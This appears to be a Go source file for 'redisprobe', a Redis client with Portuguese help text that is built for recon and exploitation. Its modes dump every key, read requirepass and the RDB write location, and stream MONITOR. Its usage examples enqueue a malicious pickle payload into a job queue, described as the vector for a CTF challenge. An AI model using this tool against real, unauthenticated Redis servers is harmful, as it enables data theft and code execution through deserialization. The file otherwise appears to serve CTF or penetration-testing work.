package main

import (
	"bufio"
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const version = "1.0"

type options struct {
	host    string
	port    int
	pass    string
	user    string
	db      int
	timeout time.Duration
	b64     bool
	raw     bool
	json    bool
	args    []string
	mode    string
	scanN   int
}

func usage() {
	fmt.Fprintf(os.Stderr, `redisprobe %s — cliente Redis (RESP) para recon e exploração

USO
  redisprobe [-h HOST] [-p PORT] [opções] <COMANDO [args...]>
  redisprobe [-h HOST] [-p PORT] -recon | -dump | -monitor | -cli

CONEXÃO
  -H, -host <host>   host do Redis                               (padrão: 127.0.0.1)
  -p, -port <n>      porta                                       (padrão: 6379)
  -a, -pass <senha>  AUTH (se exigir senha)
  -user <nome>       usuário para AUTH (Redis 6+ ACL)
  -n, -db <n>        SELECT do banco                             (padrão: 0)
  -timeout <s>       timeout de conexão/leitura                  (padrão: 5)

MODOS
  -recon             PING + INFO + CONFIG GET dir + DBSIZE + amostra de KEYS
  -dump              percorre TODAS as chaves (SCAN) e imprime tipo + valor
  -monitor           stream do MONITOR (todos os comandos que chegam ao servidor)
  -cli               shell interativo (um comando por linha, como o redis-cli)
  -scan-count <n>    tamanho de página do SCAN no -dump              (padrão: 500)

VALOR BINÁRIO (para payloads)
  -b64               o ÚLTIMO argumento do comando está em base64 e é decodificado
                     para bytes crus antes de enviar. Ex.: RPUSH fila <pickle-b64> -b64
  -raw               imprime as respostas cruas (sem formatação de tipo)

SAÍDA
  -json              NDJSON em stdout, um evento por linha (begin/finding/host/
                     loot/log/end), para consumo por outra ferramenta. Sem a flag,
                     a saída de texto é a de sempre; o progresso fica no stderr.

EXEMPLOS
  # recon completo (o primeiro contato da ctf-06)
  redisprobe -H 172.18.0.1 -recon

  # comando avulso, como no redis-cli
  redisprobe -H 172.18.0.1 KEYS '*'
  redisprobe -H 172.18.0.1 LRANGE xg:jobs 0 -1

  # despejar todas as chaves de um Redis sem auth
  redisprobe -H 172.18.0.1 -dump

  # enfileirar um pickle malicioso (bytes crus vindos de base64) — vetor da ctf-06
  redisprobe -H 172.18.0.1 RPUSH xg:jobs "$(base64 -w0 payload.pickle)" -b64
  redisprobe -H 172.18.0.1 LRANGE pwn:out 0 -1

  # acompanhar o worker consumindo a fila
  redisprobe -H 172.18.0.1 -monitor

  # eventos NDJSON (uma linha por fato) em vez do texto
  redisprobe -H 172.18.0.1 -recon -json | jq -c .
`, version)
}

func die(format string, a ...any) {
	msg := fmt.Sprintf(format, a...)
	finish(false, msg)
	fmt.Fprintf(os.Stderr, "redisprobe: %s\n", msg)
	fmt.Fprintln(os.Stderr, `tente "redisprobe -h"`)
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{host: "127.0.0.1", port: 6379, timeout: 5 * time.Second, scanN: 500}
	i := 0
	next := func(name string) string {
		if i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		i++
		return argv[i]
	}
	for ; i < len(argv); i++ {
		a := argv[i]
		if o.mode == "cmd-start" {
			switch a {
			case "-b64":
				o.b64 = true
			case "-raw":
				o.raw = true
			case "-json", "--json":
				o.json = true
			default:
				o.args = append(o.args, a)
			}
			continue
		}
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-H", "-host":
			o.host = next(a)
		case "-p", "-port":
			o.port, _ = strconv.Atoi(next(a))
		case "-a", "-pass", "-auth":
			o.pass = next(a)
		case "-user":
			o.user = next(a)
		case "-n", "-db":
			o.db, _ = strconv.Atoi(next(a))
		case "-timeout":
			v, _ := strconv.Atoi(next(a))
			o.timeout = time.Duration(v) * time.Second
		case "-recon":
			o.mode = "recon"
		case "-dump":
			o.mode = "dump"
		case "-monitor":
			o.mode = "monitor"
		case "-cli":
			o.mode = "cli"
		case "-scan-count":
			o.scanN, _ = strconv.Atoi(next(a))
		case "-b64":
			o.b64 = true
		case "-raw":
			o.raw = true
		case "-json", "--json":
			o.json = true
		default:
			if strings.HasPrefix(a, "-") && o.mode == "" && len(o.args) == 0 {
				die("opção desconhecida: %s", a)
			}
			o.args = append(o.args, a)
			o.mode = "cmd-start"
		}
	}
	if o.mode == "cmd-start" {
		o.mode = "cmd"
	}
	if o.mode == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nredisprobe: informe um comando ou um modo (-recon/-dump/-monitor/-cli)")
		os.Exit(2)
	}
	if o.port < 1 || o.port > 65535 {
		die("porta inválida: %d", o.port)
	}
	return o
}

type conn struct {
	c  net.Conn
	br *bufio.Reader
	to time.Duration
}

func dial(ctx context.Context, o *options) (*conn, error) {
	d := net.Dialer{Timeout: o.timeout}
	c, err := d.DialContext(ctx, "tcp", net.JoinHostPort(o.host, strconv.Itoa(o.port)))
	if err != nil {
		return nil, err
	}
	rc := &conn{c: c, br: bufio.NewReaderSize(c, 64*1024), to: o.timeout}
	if o.pass != "" {
		var args []string
		if o.user != "" {
			args = []string{"AUTH", o.user, o.pass}
		} else {
			args = []string{"AUTH", o.pass}
		}
		if _, err := rc.command(args, -1); err != nil {
			c.Close()
			return nil, fmt.Errorf("AUTH: %w", err)
		}
	}
	if o.db != 0 {
		if _, err := rc.command([]string{"SELECT", strconv.Itoa(o.db)}, -1); err != nil {
			c.Close()
			return nil, fmt.Errorf("SELECT: %w", err)
		}
	}
	return rc, nil
}

func encode(args []string, b64idx int) ([]byte, error) {
	var b []byte
	b = append(b, '*')
	b = strconv.AppendInt(b, int64(len(args)), 10)
	b = append(b, '\r', '\n')
	for idx, a := range args {
		raw := []byte(a)
		if idx == b64idx {
			dec, err := base64.StdEncoding.DecodeString(strings.TrimSpace(a))
			if err != nil {
				return nil, fmt.Errorf("argumento base64 inválido: %w", err)
			}
			raw = dec
		}
		b = append(b, '$')
		b = strconv.AppendInt(b, int64(len(raw)), 10)
		b = append(b, '\r', '\n')
		b = append(b, raw...)
		b = append(b, '\r', '\n')
	}
	return b, nil
}

func (rc *conn) command(args []string, b64idx int) (any, error) {
	payload, err := encode(args, b64idx)
	if err != nil {
		return nil, err
	}
	rc.c.SetDeadline(time.Now().Add(rc.to))
	if _, err := rc.c.Write(payload); err != nil {
		return nil, err
	}
	return rc.readReply()
}

func (rc *conn) readReply() (any, error) {
	line, err := rc.readLine()
	if err != nil {
		return nil, err
	}
	if len(line) == 0 {
		return nil, fmt.Errorf("resposta vazia")
	}
	body := line[1:]
	switch line[0] {
	case '+':
		return body, nil
	case '-':
		return nil, fmt.Errorf("%s", body)
	case ':':
		return body, nil
	case ',', '#', '_':
		if line[0] == '_' {
			return nil, nil
		}
		return body, nil
	case '$', '=':
		n, _ := strconv.Atoi(body)
		if n < 0 {
			return nil, nil
		}
		buf := make([]byte, n+2)
		if _, err := io.ReadFull(rc.br, buf); err != nil {
			return nil, err
		}
		return string(buf[:n]), nil
	case '*', '>', '~':
		n, _ := strconv.Atoi(body)
		if n < 0 {
			return nil, nil
		}
		arr := make([]any, 0, n)
		for j := 0; j < n; j++ {
			el, err := rc.readReply()
			if err != nil {
				return arr, err
			}
			arr = append(arr, el)
		}
		return arr, nil
	case '%':
		n, _ := strconv.Atoi(body)
		if n < 0 {
			return nil, nil
		}
		arr := make([]any, 0, n*2)
		for j := 0; j < n*2; j++ {
			el, err := rc.readReply()
			if err != nil {
				return arr, err
			}
			arr = append(arr, el)
		}
		return arr, nil
	default:
		return line, nil
	}
}

func (rc *conn) readLine() (string, error) {
	rc.c.SetDeadline(time.Now().Add(rc.to))
	line, err := rc.br.ReadString('\n')
	if err != nil {
		return "", err
	}
	return strings.TrimRight(line, "\r\n"), nil
}

func render(v any, indent string) string {
	switch t := v.(type) {
	case nil:
		return indent + "(nil)"
	case string:
		return indent + t
	case []byte:
		return indent + string(t)
	case []any:
		if len(t) == 0 {
			return indent + "(empty)"
		}
		var sb strings.Builder
		for i, el := range t {
			if i > 0 {
				sb.WriteByte('\n')
			}
			sb.WriteString(fmt.Sprintf("%s%d) %s", indent, i+1, strings.TrimPrefix(render(el, ""), "")))
		}
		return sb.String()
	default:
		return fmt.Sprintf("%s%v", indent, t)
	}
}

func main() {
	o := parseArgs(os.Args[1:])
	jsonOut = o.json
	emitBegin(os.Args[1:])
	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()

	if jsonOut {
		sig := make(chan os.Signal, 1)
		signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
		go func() {
			<-sig
			finish(false, "interrompido")
			os.Exit(130)
		}()
	}

	rc, err := dial(ctx, o)
	if err != nil {
		die("conexão com %s:%d falhou: %v", o.host, o.port, err)
	}
	defer rc.c.Close()

	probeServer(rc, o)

	switch o.mode {
	case "recon":
		runRecon(rc, o)
	case "dump":
		runDump(rc, o)
	case "monitor":
		runMonitor(ctx, rc)
	case "cli":
		runCLI(rc, o)
	default:
		b64idx := -1
		if o.b64 {
			b64idx = len(o.args) - 1
		}
		reply, err := rc.command(o.args, b64idx)
		if err != nil {
			finish(false, err.Error())
			fmt.Fprintf(os.Stderr, "(error) %v\n", err)
			os.Exit(1)
		}
		if o.raw {
			if jsonOut {
				emitLog("info", clip(rawString(reply), previewMax))
			} else {
				fmt.Print(rawString(reply))
			}
		} else {
			if jsonOut {
				emitLog("info", clip(render(reply, ""), previewMax))
			} else {
				fmt.Println(render(reply, ""))
			}
		}
	}
	finish(true, "")
}

const previewMax = 512

func probeServer(rc *conn, o *options) {
	if !jsonOut {
		return
	}
	if _, err := rc.command([]string{"PING"}, -1); err != nil {
		emitLog("warn", "PING: "+err.Error())
		return
	}
	if o.pass == "" && o.user == "" {
		f := ev{
			"ftype": "redis-unauth",
			"sev":   "high",
			"title": "Redis responde sem exigir AUTH",
			"host":  o.host,
			"port":  o.port,
		}
		emit("finding", f)
	}
	h := ev{"source": "redisprobe", "ip": o.host}
	if ta, ok := rc.c.RemoteAddr().(*net.TCPAddr); ok && ta.IP != nil {
		h["ip"] = ta.IP.String()
		if o.host != ta.IP.String() {
			h["name"] = o.host
		}
	}
	if reply, err := rc.command([]string{"INFO", "server"}, -1); err == nil {
		kv := parseInfo(fmt.Sprintf("%v", reply))
		if v := kv["os"]; v != "" {
			h["os"] = v
		}
		if v := kv["redis_version"]; v != "" {
			h["redis_version"] = v
		}
	} else {
		emitLog("warn", "INFO server: "+err.Error())
	}
	emit("host", h)
}

func parseInfo(s string) map[string]string {
	kv := make(map[string]string)
	for _, ln := range strings.Split(s, "\n") {
		ln = strings.TrimSpace(ln)
		if ln == "" || strings.HasPrefix(ln, "#") {
			continue
		}
		if i := strings.IndexByte(ln, ':'); i > 0 {
			kv[ln[:i]] = ln[i+1:]
		}
	}
	return kv
}

func rawString(v any) string {
	switch t := v.(type) {
	case string:
		return t
	case []any:
		var sb strings.Builder
		for _, el := range t {
			sb.WriteString(rawString(el))
			sb.WriteByte('\n')
		}
		return sb.String()
	case nil:
		return ""
	default:
		return fmt.Sprintf("%v", t)
	}
}

func runRecon(rc *conn, o *options) {
	steps := [][]string{
		{"PING"},
		{"INFO", "server"},
		{"INFO", "replication"},
		{"INFO", "keyspace"},
		{"CONFIG", "GET", "dir"},
		{"CONFIG", "GET", "dbfilename"},
		{"CONFIG", "GET", "requirepass"},
		{"ACL", "WHOAMI"},
		{"DBSIZE"},
	}
	for _, s := range steps {
		reply, err := rc.command(s, -1)
		if !jsonOut {
			fmt.Printf("\n=== %s ===\n", strings.Join(s, " "))
		}
		if err != nil {
			if jsonOut {
				emitLog("error", strings.Join(s, " ")+": "+err.Error())
			} else {
				fmt.Printf("(error) %v\n", err)
			}
			continue
		}
		if jsonOut {
			emitLog("info", strings.Join(s, " ")+" => "+clip(render(reply, ""), previewMax))
		} else {
			fmt.Println(render(reply, ""))
		}
	}
	if !jsonOut {
		fmt.Printf("\n=== amostra de chaves (SCAN, até 50) ===\n")
	}
	keys := scanKeys(rc, o.scanN, 50)
	for _, k := range keys {
		t, _ := rc.command([]string{"TYPE", k}, -1)
		if jsonOut {
			l := ev{"key": k}
			if typ := fmt.Sprintf("%v", t); typ != "" && typ != "<nil>" {
				l["type"] = typ
			}
			emit("loot", l)
			continue
		}
		fmt.Printf("  %-40s [%v]\n", k, t)
	}
	fmt.Fprintf(os.Stderr, "\n[*] dica: CONFIG GET dir + dbfilename revelam onde o RDB é gravado (vetor de escrita de arquivo).\n")
}

func scanKeys(rc *conn, count, limit int) []string {
	cursor := "0"
	var keys []string
	for {
		reply, err := rc.command([]string{"SCAN", cursor, "COUNT", strconv.Itoa(count)}, -1)
		if err != nil {
			if r2, e2 := rc.command([]string{"KEYS", "*"}, -1); e2 == nil {
				if arr, ok := r2.([]any); ok {
					for _, el := range arr {
						keys = append(keys, fmt.Sprintf("%v", el))
					}
				}
			}
			return keys
		}
		arr, ok := reply.([]any)
		if !ok || len(arr) != 2 {
			return keys
		}
		cursor = fmt.Sprintf("%v", arr[0])
		if page, ok := arr[1].([]any); ok {
			for _, el := range page {
				keys = append(keys, fmt.Sprintf("%v", el))
				if limit > 0 && len(keys) >= limit {
					return keys
				}
			}
		}
		if cursor == "0" {
			return keys
		}
	}
}

func runDump(rc *conn, o *options) {
	keys := scanKeys(rc, o.scanN, 0)
	fmt.Fprintf(os.Stderr, "[*] %d chave(s)\n", len(keys))
	for _, k := range keys {
		t, _ := rc.command([]string{"TYPE", k}, -1)
		typ := fmt.Sprintf("%v", t)
		if !jsonOut {
			fmt.Printf("\n# %s (%s)\n", k, typ)
		}
		var val any
		switch typ {
		case "string":
			val, _ = rc.command([]string{"GET", k}, -1)
		case "list":
			val, _ = rc.command([]string{"LRANGE", k, "0", "-1"}, -1)
		case "set":
			val, _ = rc.command([]string{"SMEMBERS", k}, -1)
		case "zset":
			val, _ = rc.command([]string{"ZRANGE", k, "0", "-1", "WITHSCORES"}, -1)
		case "hash":
			val, _ = rc.command([]string{"HGETALL", k}, -1)
		case "stream":
			val, _ = rc.command([]string{"XRANGE", k, "-", "+"}, -1)
		default:
			val, _ = rc.command([]string{"DUMP", k}, -1)
		}
		if jsonOut {
			l := ev{"key": k}
			if val != nil {
				l["preview"] = clip(render(val, ""), previewMax)
			}
			if typ != "" && typ != "<nil>" {
				l["type"] = typ
			}
			if s, ok := val.(string); ok {
				l["bytes"] = len(s)
			}
			emit("loot", l)
			continue
		}
		fmt.Println(render(val, "  "))
	}
}

func runMonitor(ctx context.Context, rc *conn) {
	if _, err := rc.command([]string{"MONITOR"}, -1); err != nil {
		die("MONITOR: %v", err)
	}
	fmt.Fprintln(os.Stderr, "[*] MONITOR ativo (Ctrl+C para sair)")
	go func() { <-ctx.Done(); rc.c.Close() }()
	for {
		rc.c.SetDeadline(time.Now().Add(time.Hour))
		line, err := rc.br.ReadString('\n')
		if err != nil {
			return
		}
		if jsonOut {
			emitLog("info", strings.TrimRight(line, "\r\n"))
			continue
		}
		fmt.Print(line)
	}
}

func runCLI(rc *conn, o *options) {
	fmt.Fprintf(os.Stderr, "[*] redisprobe cli em %s:%d — um comando por linha, Ctrl+D para sair\n", o.host, o.port)
	sc := bufio.NewScanner(os.Stdin)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for {
		fmt.Fprintf(os.Stderr, "%s:%d> ", o.host, o.port)
		if !sc.Scan() {
			return
		}
		args := splitArgs(sc.Text())
		if len(args) == 0 {
			continue
		}
		if strings.EqualFold(args[0], "quit") || strings.EqualFold(args[0], "exit") {
			return
		}
		reply, err := rc.command(args, -1)
		if err != nil {
			if jsonOut {
				emitLog("error", err.Error())
			} else {
				fmt.Printf("(error) %v\n", err)
			}
			continue
		}
		if jsonOut {
			emitLog("info", clip(render(reply, ""), previewMax))
			continue
		}
		fmt.Println(render(reply, ""))
	}
}

func splitArgs(line string) []string {
	var args []string
	var cur strings.Builder
	var quote rune
	inWord := false
	for _, r := range line {
		switch {
		case quote != 0:
			if r == quote {
				quote = 0
			} else {
				cur.WriteRune(r)
			}
		case r == '\'' || r == '"':
			quote = r
			inWord = true
		case r == ' ' || r == '\t':
			if inWord {
				args = append(args, cur.String())
				cur.Reset()
				inWord = false
			}
		default:
			cur.WriteRune(r)
			inWord = true
		}
	}
	if inWord {
		args = append(args, cur.String())
	}
	return args
}
